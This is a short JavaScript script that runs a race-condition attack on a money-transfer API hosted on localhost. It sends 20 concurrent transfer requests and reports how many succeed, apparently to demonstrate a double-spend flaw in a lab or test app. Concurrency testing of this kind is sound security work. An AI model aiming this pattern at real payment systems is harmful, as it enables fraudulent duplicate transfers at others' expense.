const TOTAL_REQUESTS = 20;
const TRANSFER_AMOUNT = 20;

async function sendTransfer() {
    try {
        const response = await fetch(
            "http://localhost:3000/api/v2/transfer",
            {
                method: "POST",
                headers: {
                    "Content-Type": "application/json"
                },
                body: JSON.stringify({
                    senderId: 1,
                    receiverId: 2,
                    amount: TRANSFER_AMOUNT
                })
            }
        );

        const data = await response.json();

        return {
            success: response.ok,
            status: response.status,
            message: data.message
        };

    } catch (error) {
        return {
            success: false,
            message: error.message
        };
    }
}

async function runAttack() {
    console.log("=== RACE CONDITION ATTACK ===");
    console.log("Total requests:", TOTAL_REQUESTS);
    console.log("Amount per transfer: RM", TRANSFER_AMOUNT);
    console.log("Sending requests simultaneously...\n");

    const results = await Promise.all(
        Array.from(
            { length: TOTAL_REQUESTS },
            () => sendTransfer()
        )
    );

    const successful = results.filter(
        result => result.success
    ).length;

    const failed = results.length - successful;

    console.log("=== ATTACK RESULTS ===");
    console.log("Total requests:", results.length);
    console.log("Successful transfers:", successful);
    console.log("Failed transfers:", failed);
    console.log(
        "Total amount requested: RM",
        TOTAL_REQUESTS * TRANSFER_AMOUNT
    );
    console.log(
        "Total amount reported successful: RM",
        successful * TRANSFER_AMOUNT
    );
}

runAttack();
